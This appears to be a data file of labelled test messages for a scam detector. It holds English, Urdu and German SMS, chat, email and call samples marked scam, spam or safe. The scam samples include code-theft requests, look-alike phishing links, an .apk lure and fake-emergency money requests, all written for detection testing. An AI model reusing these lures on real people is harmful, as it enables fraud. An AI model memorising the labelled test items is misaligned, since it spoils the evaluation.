    {'name': "DM (set 3): Hey dad it's me, I'm using a friend's phone, min", 'label': 'scam', 'mode': 'sms', 'sender': '+1 (917) 555-0123', 'body': "Hey dad it's me, I'm using a friend's phone, mine got stolen. Can you lend me $300 for a train ticket? Please send to this Cash App: $kyle2009"},
    {'name': 'DM (set 3): Hi sorry, I put your number by mistake when sign', 'label': 'scam', 'mode': 'sms', 'sender': '+1 (305) 555-0177', 'body': 'Hi sorry, I put your number by mistake when signing up and a WhatsApp code came to you. Could you share that code with me please?'},
    {'name': 'DM (set 3): Your Facebook page has been flagged for violatin', 'label': 'scam', 'mode': 'sms', 'sender': 'Meta Business Support', 'body': 'Your Facebook page has been flagged for violating trademark policy. To avoid permanent removal, confirm ownership here: https://business-meta-support.com/case/88213'},
    {'name': "DM (set 3): Hi, I'm Emma, a crypto trading coach. My student", 'label': 'scam', 'mode': 'sms', 'sender': '+1 (424) 555-0158', 'body': "Hi, I'm Emma, a crypto trading coach. My students made 40% profit last month. Do you want me to teach you? We can start with only $200"},
    {'name': 'DM (set 3): bro is this you?? 😂 everyone is sharing this htt', 'label': 'scam', 'mode': 'sms', 'sender': 'Jake', 'body': 'bro is this you?? 😂 everyone is sharing this https://bit.ly/4kq9vZ'},
    {'name': "DM (set 3): Congratulations! You've been selected for a remo", 'label': 'scam', 'mode': 'sms', 'sender': '+1 (520) 555-0133', 'body': "Congratulations! You've been selected for a remote job: like YouTube videos and get paid $5 per like, up to $300 daily. Send your full name to start."},
    {'name': 'DM (set 3): Beta I changed my number, this is the new one. Y', 'label': 'safe', 'mode': 'sms', 'sender': 'Mom', 'body': 'Beta I changed my number, this is the new one. Your aunt says hi'},
    {'name': 'DM (set 3): Did you get the verification code for the confer', 'label': 'safe', 'mode': 'sms', 'sender': 'Sana', 'body': "Did you get the verification code for the conference wifi? It's on the badge"},
    {'name': "DM (set 3): I'm a part time tutor now, teaching math on week", 'label': 'safe', 'mode': 'sms', 'sender': 'Ravi', 'body': "I'm a part time tutor now, teaching math on weekends. Want to grab chai later?"},
    {'name': 'DM (set 3): Someone tried to log in to your account from a n', 'label': 'safe', 'mode': 'sms', 'sender': 'Instagram', 'body': 'Someone tried to log in to your account from a new device. If this was you, you can ignore this message.'},
    {'name': 'DM (set 3): Check out this video from our trip! https://yout', 'label': 'safe', 'mode': 'sms', 'sender': 'Bilal', 'body': 'Check out this video from our trip! https://youtu.be/dQw4w9WgXcQ'},
    {'name': 'DM (set 3): Sent you $50 on Zelle for your birthday, buy som', 'label': 'safe', 'mode': 'sms', 'sender': 'Dad', 'body': 'Sent you $50 on Zelle for your birthday, buy something nice'},
    {'name': 'DM (set 3): Your project has been flagged for a plagiarism c', 'label': 'safe', 'mode': 'sms', 'sender': 'Professor Kim', 'body': 'Your project has been flagged for a plagiarism check, which is routine. No action needed.'},
    {'name': 'DM (set 4): Hi, this is Olivia from Indeed HR. We reviewed y', 'label': 'scam', 'mode': 'sms', 'sender': '+1 (702) 555-0164', 'body': 'Hi, this is Olivia from Indeed HR. We reviewed your profile and have a flexible online position: complete 30 simple app-rating tasks a day and receive 150-400 USD daily. Add me on Telegram @olivia_hr_desk'},
    {'name': "DM (set 4): Mum it's me, this is my new number. My bank app ", 'label': 'scam', 'mode': 'sms', 'sender': '+44 7400 123987', 'body': "Mum it's me, this is my new number. My bank app is locked, can you pay a bill for me? It's £720, I'll send the details"},
    {'name': 'DM (set 4): Hello, I am from WhatsApp support team. We detec', 'label': 'scam', 'mode': 'sms', 'sender': '+1 (812) 555-0109', 'body': 'Hello, I am from WhatsApp support team. We detected unusual activity. Please send us the 6-digit verification code we just sent you to keep your account active.'},
    {'name': 'DM (set 4): Congratulations! Your account is eligible for th', 'label': 'scam', 'mode': 'sms', 'sender': 'Instagram Verification Team', 'body': 'Congratulations! Your account is eligible for the blue badge. Apply before your eligibility expires: https://ig-verify-badge.net/apply'},
    {'name': 'DM (set 4): Hey, wrong number? Anyway nice to meet you 😊 I t', 'label': 'scam', 'mode': 'sms', 'sender': 'Sophie', 'body': 'Hey, wrong number? Anyway nice to meet you 😊 I trade gold and crypto with my uncle, made 30% last week. Want me to show you the platform?'},
    {'name': 'DM (set 4): Is this really you in this photo?? https://tinyu', 'label': 'scam', 'mode': 'sms', 'sender': 'Chris', 'body': 'Is this really you in this photo?? https://tinyurl.com/photo-share-22'},
    {'name': 'DM (set 4): Amazon Prime Video is hiring remote reviewers. E', 'label': 'scam', 'mode': 'sms', 'sender': '+1 (213) 555-0177', 'body': 'Amazon Prime Video is hiring remote reviewers. Earn $50 for each review, paid same day. Reply YES to receive the onboarding link.'},
    {'name': 'DM (set 4): Your account will be disabled in 12 hours becaus', 'label': 'scam', 'mode': 'sms', 'sender': 'Facebook Admin', 'body': 'Your account will be disabled in 12 hours because someone reported your posts. If you think this is a mistake, submit an appeal: https://facebook-appeal-review.com'},
    {'name': "DM (set 4): New phone who dis 😂 jk it's Hannah, finally upgr", 'label': 'safe', 'mode': 'sms', 'sender': 'Hannah', 'body': "New phone who dis 😂 jk it's Hannah, finally upgraded. Saturday still on?"},
    {'name': "DM (set 4): Your WhatsApp code is 482-913. Don't share it wi", 'label': 'safe', 'mode': 'sms', 'sender': 'WhatsApp', 'body': "Your WhatsApp code is 482-913. Don't share it with anyone. WhatsApp will never ask for it."},
    {'name': 'DM (set 4): Beta, I sent the money for your books on Easypai', 'label': 'safe', 'mode': 'sms', 'sender': 'Uncle Tariq', 'body': 'Beta, I sent the money for your books on Easypaisa, let me know when it arrives'},
    {'name': 'DM (set 4): The client flagged two issues in the report, can', 'label': 'safe', 'mode': 'sms', 'sender': 'Jamie (work)', 'body': 'The client flagged two issues in the report, can you take a look before 3? Thanks'},
    {'name': 'DM (set 4): Your Instagram account was logged into from Chro', 'label': 'safe', 'mode': 'sms', 'sender': 'Instagram', 'body': 'Your Instagram account was logged into from Chrome on Windows. If this was you, no action is needed.'},
    {'name': "DM (set 4): lol you're in this video from the wedding 😂 http", 'label': 'safe', 'mode': 'sms', 'sender': 'Mia', 'body': "lol you're in this video from the wedding 😂 https://www.instagram.com/reel/C9xyz123/"},
    {'name': "DM (set 4): Team: I've been selected to coach the regional a", 'label': 'safe', 'mode': 'sms', 'sender': 'Coach Dan', 'body': "Team: I've been selected to coach the regional all-stars! Practice schedule coming soon"},
    {'name': "DM (set 4): I'm doing some freelance product reviews for a t", 'label': 'safe', 'mode': 'sms', 'sender': 'Leo', 'body': "I'm doing some freelance product reviews for a tech blog now, pays okay. How's the job hunt going?"},
    {'name': 'DM (set 4): I have some data entry tasks for you on the Q3 s', 'label': 'safe', 'mode': 'sms', 'sender': 'Priya (work)', 'body': 'I have some data entry tasks for you on the Q3 sheet, no rush, by Friday is fine'},
    {'name': "DM (set 4): We'll send you a verification code to confirm th", 'label': 'safe', 'mode': 'sms', 'sender': 'Bank of America', 'body': "We'll send you a verification code to confirm this change. Never share it with anyone."},
    {'name': 'WhatsApp copy-paste: task scam (2-part dates)', 'label': 'scam', 'mode': 'sms', 'sender': '', 'body': '[10/20, 3:41 PM] +1 (213) 555-0187: Hello dear, I am Linda from the recruitment team\n[10/20, 3:41 PM] +1 (213) 555-0187: Remote part time job, earn $300-$800 daily just liking videos\n[10/20, 3:42 PM] Jordan Lee: who is this?\n[10/20, 3:44 PM] +1 (213) 555-0187: Contact our receptionist on Telegram: https://t.me/amz_task_hr', 'expect_category': 'Job / recruitment scam'},
    {'name': "WhatsApp export (Android): 'Hi Mum' new number", 'label': 'scam', 'mode': 'sms', 'sender': '', 'body': "20/10/2026, 15:41 - Messages and calls are end-to-end encrypted. No one outside of this chat can read them.\n20/10/2026, 15:41 - +44 7700 900123: Hi mum, I dropped my phone, this is my new number\n20/10/2026, 15:42 - Jordan: who is this??\n20/10/2026, 15:43 - +44 7700 900123: <Media omitted>\n20/10/2026, 15:44 - +44 7700 900123: Can you transfer £480 to pay a bill urgently? I'll pay you back tomorrow", 'expect_category': 'Family-emergency scam'},
    {'name': 'WhatsApp copy-paste: family chat (safe)', 'label': 'safe', 'mode': 'sms', 'sender': '', 'body': "[10/20, 6:01 PM] Mom: Did you eat beta?\n[10/20, 6:05 PM] Jordan: Yes ammi\n[10/20, 6:06 PM] Mom: Good. Call your aunt tomorrow, it's her birthday"},
    {'name': "WhatsApp: your own scary reply isn't held against them (safe)", 'label': 'safe', 'mode': 'sms', 'sender': '', 'body': '[10/20, 9:00 AM] Sam: Lunch at 1?\n[10/20, 9:02 AM] Jordan Lee: sure. btw I got a text saying my account is suspended and to verify my bank details urgently lol, scammers\n[10/20, 9:03 AM] Sam: haha ignore it'},
    {'name': "WhatsApp export: 'Beacon Hill Staffing' recruiter opener (real, Oct 2026)", 'label': 'scam', 'mode': 'sms', 'sender': '', 'body': "7/28/25, 13:54 - Messages and calls are end-to-end encrypted. Only people in this chat can read, listen to, or share them. *Learn more*\n7/28/25, 13:54 - \n7/28/25, 13:54 - +1 (680) 677-3260: Hello\n7/28/25, 14:21 - Jordan Lee: Hi\n7/28/25, 14:21 - +1 (680) 677-3260: I'm Jessica Hayes from Beacon Hill Staffing. We have an offer that could be a great fit for you. Are you interested in details?", 'expect_category': 'Fake recruiter (employer impersonation)'},
    {'name': 'Text: unknown staffing recruiter opener (any firm)', 'label': 'spam', 'mode': 'sms', 'sender': '+1 (346) 555-0190', 'body': 'Hi, this is Rachel with Apex Talent Staffing. We have a remote position that could be a perfect fit for you. Are you interested?'},
    {'name': 'Email: genuine Beacon Hill recruiter from its own domain', 'label': 'safe', 'mode': 'email', 'sender': 'Dana Cole <dcole@bhsg.com>', 'subject': 'Following up on our call', 'body': 'Hi Jordan, thanks for speaking with me yesterday about the analyst role at Beacon Hill Staffing. The interview is confirmed for Thursday at 2pm.'},
    {'name': 'Text: friend mentions their staffing job', 'label': 'safe', 'mode': 'sms', 'sender': 'Sam', 'body': "I'm at work, the staffing agency is crazy busy today. Dinner at 8?"},
    {'name': 'PK Urdu set 1: السلام علیکم، میں ٹی سی ایس کورئیر سے بات کر ', 'label': 'scam', 'mode': 'sms', 'sender': '+92 321 5550142', 'body': 'السلام علیکم، میں ٹی سی ایس کورئیر سے بات کر رہا ہوں۔ آپ کا پارسل آیا ہے، ڈیلیوری کنفرم کرنے کے لیے آپ کے نمبر پر آنے والا 6 ہندسوں کا کوڈ بتا دیں۔'},
    {'name': 'PK Urdu set 1: مبارک ہو! بینظیر انکم سپورٹ پروگرام کی طرف سے', 'label': 'scam', 'mode': 'sms', 'sender': '03451234567', 'body': 'مبارک ہو! بینظیر انکم سپورٹ پروگرام کی طرف سے آپ کی 25000 روپے کی رقم منظور ہو گئی ہے۔ رقم وصول کرنے کے لیے اس لنک پر رجسٹریشن کریں: bisp-online-pk.com'},
    {'name': 'PK Urdu set 1: آپ کا ای چالان واجب الادا ہے۔ جرمانہ فوری ادا', 'label': 'scam', 'mode': 'sms', 'sender': '+923001112233', 'body': 'آپ کا ای چالان واجب الادا ہے۔ جرمانہ فوری ادا کریں ورنہ گاڑی ضبط کر لی جائے گی: https://psca-echallan.cc/pay'},
    {'name': 'PK Urdu set 1: میں پی ٹی اے سے بات کر رہا ہوں، آپ کی سم بائی', 'label': 'scam', 'mode': 'sms', 'sender': '+92 300 7654321', 'body': 'میں پی ٹی اے سے بات کر رہا ہوں، آپ کی سم بائیو میٹرک تصدیق نہ ہونے کی وجہ سے 2 گھنٹے میں بند کر دی جائے گی۔ تصدیق کے لیے آپ کے نمبر پر آیا ہوا کوڈ بتائیں۔'},
    {'name': 'PK Urdu set 1: Assalam o alaikum, main Leopards courier se b', 'label': 'scam', 'mode': 'sms', 'sender': '+92 333 1234567', 'body': 'Assalam o alaikum, main Leopards courier se baat kar raha hun. Aap ka parcel aya hai, address confirm karne ke liye jo code aap ke number par aya hai woh bata dein.'},
    {'name': 'PK Urdu set 1: Aap ka JazzCash account band ho gaya hai. Dob', 'label': 'scam', 'mode': 'sms', 'sender': '03011234567', 'body': 'Aap ka JazzCash account band ho gaya hai. Dobara active karne ke liye apna PIN aur OTP is number par bhej dein.'},
    {'name': 'PK Urdu set 1: مبارک ہو! آپ نے جاز لکی ڈرا میں 50 ہزار روپے ', 'label': 'scam', 'mode': 'sms', 'sender': '+92 312 9876543', 'body': 'مبارک ہو! آپ نے جاز لکی ڈرا میں 50 ہزار روپے اور موٹر سائیکل جیت لی ہے۔ انعام وصول کرنے کے لیے 1500 روپے رجسٹریشن فیس ایزی پیسہ کریں۔'},
    {'name': 'PK Urdu set 1: Part time online job, ghar baithe rozana 3000', 'label': 'scam', 'mode': 'sms', 'sender': '+92 340 1112223', 'body': 'Part time online job, ghar baithe rozana 3000 se 5000 rupay kamayein. Sirf YouTube videos like karni hain. Telegram par rabta karein.'},
    {'name': 'PK Urdu set 1: یار میں بہت مشکل میں ہوں، فوری 20 ہزار جاز کی', 'label': 'scam', 'mode': 'sms', 'sender': 'Kamran', 'body': 'یار میں بہت مشکل میں ہوں، فوری 20 ہزار جاز کیش کر دو، کل واپس کر دوں گا۔ کسی کو مت بتانا۔'},
    {'name': 'PK Urdu set 1: ایف آئی اے سائبر کرائم: آپ کے نمبر کے خلاف شک', 'label': 'scam', 'mode': 'sms', 'sender': '+92 305 4445556', 'body': 'ایف آئی اے سائبر کرائم: آپ کے نمبر کے خلاف شکایت درج ہوئی ہے۔ گرفتاری سے بچنے کے لیے فوری رابطہ کریں۔'},
    {'name': 'PK Urdu set 1: وزارت داخلہ کا اہم نوٹیفکیشن، فائل کھول کر پڑ', 'label': 'scam', 'mode': 'sms', 'sender': '+92 311 2223334', 'body': 'وزارت داخلہ کا اہم نوٹیفکیشن، فائل کھول کر پڑھیں: Notification_2026.apk'},
    {'name': 'PK Urdu set 1: BISP 8171 se aap ke liye 25000 ki raqam aayi ', 'label': 'scam', 'mode': 'sms', 'sender': '03001234567', 'body': 'BISP 8171 se aap ke liye 25000 ki raqam aayi hai. Apna CNIC number aur OTP is number par bhejein.'},
    {'name': 'PK Urdu set 1: آپ کی بینظیر کفالت کی قسط جاری کر دی گئی ہے۔ ', 'label': 'safe', 'mode': 'sms', 'sender': '8171', 'body': 'آپ کی بینظیر کفالت کی قسط جاری کر دی گئی ہے۔ قریبی کیمپ سائٹ یا ریٹیلر سے وصول کریں۔ کسی کو اپنا پن نہ بتائیں۔'},
    {'name': 'PK Urdu set 1: آپ کی گاڑی LEA-1234 کا ای چالان جاری ہوا ہے۔ ', 'label': 'safe', 'mode': 'sms', 'sender': '8070', 'body': 'آپ کی گاڑی LEA-1234 کا ای چالان جاری ہوا ہے۔ تفصیل کے لیے echallan.psca.gop.pk ملاحظہ کریں۔'},
    {'name': 'PK Urdu set 1: بیٹا کھانا کھا لیا؟ شام کو فون کرنا', 'label': 'safe', 'mode': 'sms', 'sender': 'Ammi', 'body': 'بیٹا کھانا کھا لیا؟ شام کو فون کرنا'},
    {'name': 'PK Urdu set 1: Bhai kal cricket match hai, 5 baje ground par', 'label': 'safe', 'mode': 'sms', 'sender': 'Ali', 'body': 'Bhai kal cricket match hai, 5 baje ground par milte hain'},
    {'name': 'PK Urdu set 1: آپ کا جاز کیش او ٹی پی 482913 ہے۔ یہ کوڈ کسی ', 'label': 'safe', 'mode': 'sms', 'sender': 'JazzCash', 'body': 'آپ کا جاز کیش او ٹی پی 482913 ہے۔ یہ کوڈ کسی کو نہ بتائیں۔'},
    {'name': 'PK Urdu set 1: آپ کا پارسل آج ڈیلیور کر دیا جائے گا۔ ٹریکنگ ', 'label': 'safe', 'mode': 'sms', 'sender': 'TCS', 'body': 'آپ کا پارسل آج ڈیلیور کر دیا جائے گا۔ ٹریکنگ نمبر 7788123'},
    {'name': 'PK Urdu set 2: M&P سے رائیڈر بات کر رہا ہوں، پارسل کی تصدیق ', 'label': 'scam', 'mode': 'sms', 'sender': '+92 322 6667778', 'body': 'M&P سے رائیڈر بات کر رہا ہوں، پارسل کی تصدیق کے لیے واٹس ایپ کا کوڈ بھیج دیں'},
    {'name': 'PK Urdu set 2: PTA ki taraf se: aap ki SIM 24 ghante mein bl', 'label': 'scam', 'mode': 'sms', 'sender': '+92 301 8889990', 'body': 'PTA ki taraf se: aap ki SIM 24 ghante mein block ho jayegi, verification ke liye 1 dabayein aur code batayein'},
    {'name': 'PK Urdu set 2: احساس پروگرام: آپ کی 12000 روپے کی امداد آ گئ', 'label': 'scam', 'mode': 'sms', 'sender': '+923112223344', 'body': 'احساس پروگرام: آپ کی 12000 روپے کی امداد آ گئی ہے، رقم چیک کرنے کے لیے لنک پر کلک کریں bisp8171-gov.online'},
    {'name': 'PK Urdu set 2: Aap ka e-challan pending hai, abhi pay karein', 'label': 'scam', 'mode': 'sms', 'sender': '+92 315 1212121', 'body': 'Aap ka e-challan pending hai, abhi pay karein warna license suspend: psca-pk.top/challan'},
    {'name': 'PK Urdu set 2: میزان بینک: آپ کا اے ٹی ایم کارڈ بلاک کر دیا ', 'label': 'scam', 'mode': 'sms', 'sender': '+92 302 3434343', 'body': 'میزان بینک: آپ کا اے ٹی ایم کارڈ بلاک کر دیا گیا ہے، دوبارہ فعال کرنے کے لیے کارڈ نمبر اور پن بتائیں'},
    {'name': 'PK Urdu set 2: Mubarak ho! Daraz lucky draw mein aap ka iPho', 'label': 'scam', 'mode': 'sms', 'sender': '+92 346 5656565', 'body': 'Mubarak ho! Daraz lucky draw mein aap ka iPhone nikla hai, delivery charges 2500 Easypaisa karein'},
    {'name': 'PK Urdu set 2: گھر بیٹھے آن لائن کام، روزانہ 4000 روپے کمائی', 'label': 'scam', 'mode': 'sms', 'sender': '+92 331 7878787', 'body': 'گھر بیٹھے آن لائن کام، روزانہ 4000 روپے کمائیں، صرف پروڈکٹس کو ریٹنگ دینی ہے۔ ٹیلیگرام پر رابطہ کریں'},
    {'name': 'PK Urdu set 2: السلام علیکم، میرا اکاؤنٹ ہیک نہیں ہوا یہ میں', 'label': 'scam', 'mode': 'sms', 'sender': 'Faisal', 'body': 'السلام علیکم، میرا اکاؤنٹ ہیک نہیں ہوا یہ میں ہی ہوں، ایمرجنسی ہے 15000 ایزی پیسہ کر دیں'},
    {'name': 'PK Urdu set 2: کل ہماری بیٹی کی سالگرہ ہے، آپ سب کو دعوت ہے', 'label': 'safe', 'mode': 'sms', 'sender': 'Khala', 'body': 'کل ہماری بیٹی کی سالگرہ ہے، آپ سب کو دعوت ہے'},
    {'name': 'PK Urdu set 2: Aap ka order Daraz se dispatch ho gaya hai, t', 'label': 'safe', 'mode': 'sms', 'sender': 'Daraz', 'body': 'Aap ka order Daraz se dispatch ho gaya hai, tracking app mein dekhein'},
    {'name': 'PK Urdu set 2: آپ کے اکاؤنٹ سے 5000 روپے نکالے گئے۔ اگر یہ آ', 'label': 'safe', 'mode': 'sms', 'sender': 'MeezanBank', 'body': 'آپ کے اکاؤنٹ سے 5000 روپے نکالے گئے۔ اگر یہ آپ نے نہیں کیا تو 111-331-331 پر کال کریں۔'},
    {'name': 'PK Urdu set 2: پی ٹی اے: اپنا او ٹی پی یا پن کبھی کسی کو نہ ', 'label': 'safe', 'mode': 'sms', 'sender': 'PTA', 'body': 'پی ٹی اے: اپنا او ٹی پی یا پن کبھی کسی کو نہ بتائیں۔ دھوکہ دہی کی اطلاع 0800-55055 پر دیں۔'},
    {'name': 'Email: genuine Netflix payment declined', 'label': 'safe', 'mode': 'email', 'sender': 'Netflix <info@account.netflix.com>', 'subject': 'Your payment was declined', 'body': 'Hi Ali, we were unable to process your payment for your Netflix membership. Please update your payment details in your account settings to keep watching.'},
    {'name': 'Text: genuine Spotify subscription expired', 'label': 'safe', 'mode': 'sms', 'sender': 'Spotify', 'body': 'Spotify: Your Premium subscription has expired. Renew in the app to keep listening.'},
    {'name': 'Email: genuine LinkedIn new messages', 'label': 'safe', 'mode': 'email', 'sender': 'LinkedIn <messages-noreply@linkedin.com>', 'subject': 'You have 3 new messages', 'body': 'Hi Ali, you have 3 new messages waiting for you on LinkedIn.'},
    {'name': 'Email: genuine WhatsApp code', 'label': 'safe', 'mode': 'email', 'sender': 'WhatsApp <noreply@whatsapp.com>', 'subject': 'Your WhatsApp code', 'body': "Your WhatsApp code is 123-456. Don't share this code with anyone."},
    {"name": "Lunch plans", "label": "safe", "mode": "sms", "sender": "(703) 555-0111", "body": "Hey! Are we still on for lunch Friday at noon? Let me know."},
    {"name": "Real PayPal receipt", "label": "safe", "mode": "email", "sender": "PayPal <service@paypal.com>",
     "subject": "Your receipt from Coffee Co", "body": "You sent $4.50 USD to Coffee Co. View the details at https://www.paypal.com/activity"},
    {"name": "Bank one-time code", "label": "safe", "mode": "sms", "sender": "72975",
     "body": "Chase: Your one-time code is 448812. Don't share it. We'll never call to ask for it."},
    {"name": "Google verification code", "label": "safe", "mode": "sms", "sender": "22000", "body": "G-551203 is your Google verification code."},
    {"name": "Pharmacy pickup", "label": "safe", "mode": "sms", "sender": "287898",
     "body": "CVS Pharmacy: Your prescription is ready for pickup at 123 Main St. Reply STOP to opt out."},
    {"name": "Amazon shipping notice", "label": "safe", "mode": "email", "sender": "Amazon <shipment-tracking@amazon.com>",
     "subject": "Your package has shipped", "body": "Your order of USB-C cables has shipped. Track it at https://www.amazon.com/gp/your-account/order-details"},
    {"name": "School weather closure", "label": "safe", "mode": "sms", "sender": "68453",
     "body": "Fairfax County Public Schools: All schools are closed today due to weather. Details: https://www.fcps.edu"},
    {"name": "GitHub security notice", "label": "safe", "mode": "email", "sender": "GitHub <noreply@github.com>",
     "subject": "[GitHub] A new SSH key was added to your account",
     "body": "A new SSH key was added. If you did not add this key, remove it immediately at https://github.com/settings/keys"},
    {"name": "Real recruiter follow-up", "label": "safe", "mode": "sms", "sender": "(571) 555-0190",
     "body": "Hi Ali, this is Maria from Deloitte recruiting. Thanks for applying to the Cyber Analyst role. Are you free for a phone screen Thursday at 2pm?"},
    {'name': 'DE set 1 (email): Sehr geehrte Kundin, sehr geehrter Kunde', 'label': 'scam', 'mode': 'email', 'sender': 'Sparkasse <info@sparkasse-sicherheit-service.com>', 'body': 'Sehr geehrte Kundin, sehr geehrter Kunde, aufgrund neuer Sicherheitsrichtlinien ist eine Aktualisierung Ihres pushTAN-Verfahrens erforderlich. Bitte führen Sie die Legitimation innerhalb von 48 Stunden durch, andernfalls wird Ihr Online-Banking gesperrt. Jetzt aktualisieren: https://sparkasse-pushtan-update.com/login', 'subject': 'Wichtige Mitteilung: Aktualisierung Ihres pushTAN-Verfahrens'},
    {'name': 'DE set 1 (email): Ihr Paket konnte nicht zugestellt werden', 'label': 'scam', 'mode': 'email', 'sender': 'DHL Express <noreply@dhl-zustellung-info.top>', 'body': 'Ihr Paket konnte nicht zugestellt werden, da eine Zollgebühr von 2,99 € offen ist. Bitte bezahlen Sie die Gebühr innerhalb von 24 Stunden: https://dhl-zoll-gebuehr.top/de', 'subject': 'Ihre Sendung wartet: Zollgebühr ausstehend'},
    {'name': 'DE set 1 (email): Wir haben ungewöhnliche Aktivitäten in I', 'label': 'scam', 'mode': 'email', 'sender': 'PayPal <service@paypal-kundencenter.net>', 'body': 'Wir haben ungewöhnliche Aktivitäten in Ihrem PayPal-Konto festgestellt. Ihr Konto wurde eingeschränkt. Bitte bestätigen Sie Ihre Daten, um den vollen Zugriff wiederherzustellen: https://paypal-konto-verifizierung.net', 'subject': 'Ihr Konto wurde vorübergehend eingeschränkt'},
    {'name': 'DE set 1 (email): Nach der letzten Berechnung Ihrer Steuer', 'label': 'scam', 'mode': 'email', 'sender': 'Bundeszentralamt für Steuern <erstattung@bzst-online.info>', 'body': 'Nach der letzten Berechnung Ihrer Steuern haben Sie Anspruch auf eine Steuerrückerstattung von 742,50 €. Bitte füllen Sie das Formular aus, um die Erstattung zu erhalten: https://bzst-erstattung.info/formular', 'subject': 'Steuerrückerstattung: 742,50 €'},
    {'name': 'DE set 1 (email): Vielen Dank für Ihre Buchung. Ihr Ticket', 'label': 'safe', 'mode': 'email', 'sender': 'Deutsche Bahn <noreply@bahn.de>', 'body': 'Vielen Dank für Ihre Buchung. Ihr Ticket für die Fahrt am 12.11. von Berlin nach Hamburg finden Sie im Anhang und in der DB Navigator App.', 'subject': 'Ihre Buchungsbestätigung'},
    {'name': 'DE set 1 (email): Hallo zusammen, anbei das Protokoll vom ', 'label': 'safe', 'mode': 'email', 'sender': 'Anna Schmidt <anna.schmidt@firma-beispiel.de>', 'body': 'Hallo zusammen, anbei das Protokoll vom Teammeeting. Bitte gebt bis Freitag Bescheid, falls etwas fehlt. Viele Grüße, Anna', 'subject': 'Protokoll Teammeeting'},
    {'name': 'DE set 1 (sms): Hallo Mama, das ist meine neue Nummer. M', 'label': 'scam', 'mode': 'sms', 'sender': '+49 1521 2345678', 'body': 'Hallo Mama, das ist meine neue Nummer. Mein Handy ist kaputt. Kannst du mir kurz helfen? Ich muss heute noch eine Rechnung überweisen.'},
    {'name': 'DE set 1 (sms): DHL: Ihr Paket konnte nicht zugestellt w', 'label': 'scam', 'mode': 'sms', 'sender': '+44 7700 900123', 'body': 'DHL: Ihr Paket konnte nicht zugestellt werden. Bitte bestätigen Sie die Zustellung und zahlen Sie 1,99 € Gebühr: https://dhl-paket.de-zustellung.info'},
    {'name': 'DE set 1 (sms): Sparkasse: Ihr pushTAN-Verfahren läuft a', 'label': 'scam', 'mode': 'sms', 'sender': '+49 1609 8765432', 'body': 'Sparkasse: Ihr pushTAN-Verfahren läuft ab. Bitte erneut registrieren unter https://sparkasse-pushtan.de-verify.com, sonst wird Ihr Konto gesperrt.'},
    {'name': 'DE set 1 (sms): Herzlichen Glückwunsch! Sie haben ein iP', 'label': 'scam', 'mode': 'sms', 'sender': '+49 1767 1112223', 'body': 'Herzlichen Glückwunsch! Sie haben ein iPhone 17 gewonnen. Fordern Sie Ihren Gewinn hier an: https://gewinn-de.xyz/iphone'},
    {'name': 'DE set 1 (sms): Ihre neue Karte wurde versendet und ist ', 'label': 'safe', 'mode': 'sms', 'sender': 'Sparkasse', 'body': 'Ihre neue Karte wurde versendet und ist in den nächsten Tagen bei Ihnen. Geben Sie Ihre PIN niemals an Dritte weiter.'},
    {'name': 'DE set 1 (sms): Hey, bist du heute Abend beim Training? ', 'label': 'safe', 'mode': 'sms', 'sender': '+49 1701234567', 'body': 'Hey, bist du heute Abend beim Training? Ich bring die Bälle mit.'},
    {'name': 'DE set 1 (sms): Ihre Sendung 00340434161094042557 wird h', 'label': 'safe', 'mode': 'sms', 'sender': 'DHL', 'body': 'Ihre Sendung 00340434161094042557 wird heute zwischen 14 und 16 Uhr zugestellt. Sendungsverfolgung in der DHL App.'},
    {'name': 'DE set 1 (social): Hey! Wir suchen Markenbotschafter für un', 'label': 'scam', 'mode': 'sms', 'sender': '', 'body': 'Hey! Wir suchen Markenbotschafter für unsere Kollektion 😍 Schreib uns, um dein kostenloses Produkt zu bekommen! Du zahlst nur die Versandkosten von 9,95 € über unseren Shop: https://fashion-ambassador.shop'},
    {'name': 'DE set 1 (social): Hi, bist du gerade online? Ich brauche s', 'label': 'scam', 'mode': 'sms', 'sender': '', 'body': 'Hi, bist du gerade online? Ich brauche schnell deine Hilfe. Mir ist aus Versehen ein Code an deine Nummer geschickt worden, kannst du ihn mir bitte schicken?'},
    {'name': 'DE set 1 (social): Hallo, ich kaufe Ihren Artikel. Ich habe', 'label': 'scam', 'mode': 'sms', 'sender': '', 'body': 'Hallo, ich kaufe Ihren Artikel. Ich habe bereits über Kleinanzeigen "Sicher bezahlen" bezahlt. Bitte bestätigen Sie die Zahlung hier, um Ihr Geld zu erhalten: https://kleinanzeigen-sicher-bezahlen.com/auszahlung'},
    {'name': 'DE set 1 (social): Danke für die Einladung zum Geburtstag! ', 'label': 'safe', 'mode': 'sms', 'sender': '', 'body': 'Danke für die Einladung zum Geburtstag! Ich komme gern, soll ich einen Kuchen mitbringen?'},
    {'name': 'DE set 1 (telegram): Hallo! Wir bieten einen Nebenjob von zu ', 'label': 'scam', 'mode': 'sms', 'sender': '', 'body': 'Hallo! Wir bieten einen Nebenjob von zu Hause an: täglich 150–300 € verdienen, nur 30 Minuten am Tag. Schreiben Sie unserer Managerin auf Telegram: https://t.me/anna_job_hr'},
    {'name': 'DE set 1 (telegram): Krypto-Trading mit garantierter Rendite ', 'label': 'scam', 'mode': 'sms', 'sender': '', 'body': 'Krypto-Trading mit garantierter Rendite von 20 % pro Woche! Treten Sie unserer Telegram-Gruppe bei und verdoppeln Sie Ihr Geld: t.me/+AbCdEfInvest'},
    {'name': 'DE set 1 (telegram): Telegram Support: Ihr Konto wird in 24 S', 'label': 'scam', 'mode': 'sms', 'sender': '', 'body': 'Telegram Support: Ihr Konto wird in 24 Stunden gesperrt, weil verdächtige Aktivität festgestellt wurde. Bestätigen Sie Ihr Konto mit dem Code, den Sie per SMS erhalten haben, und senden Sie ihn uns.'},
    {'name': 'DE set 1 (telegram): Hier ist der Link zum Fotoalbum von der ', 'label': 'safe', 'mode': 'sms', 'sender': '', 'body': 'Hier ist der Link zum Fotoalbum von der Hochzeit: https://photos.app.goo.gl/abc123 Viel Spaß beim Anschauen!'},
    {'name': 'DE set 1 (telegram): Die Abfahrt des Busses verschiebt sich a', 'label': 'safe', 'mode': 'sms', 'sender': '', 'body': 'Die Abfahrt des Busses verschiebt sich auf 9:30 Uhr. Treffpunkt bleibt der Parkplatz am Rathaus.'},
    {'name': 'DE set 1 (call): Hier ist die Polizei. Ihre Tochter hat e', 'label': 'scam', 'mode': 'call', 'sender': '+49 30 12345678', 'body': 'Hier ist die Polizei. Ihre Tochter hat einen schweren Unfall verursacht, bei dem eine Frau gestorben ist. Damit sie nicht in Untersuchungshaft muss, ist eine Kaution von 40.000 Euro fällig. Ein Kollege holt das Geld oder Schmuck bei Ihnen ab.'},
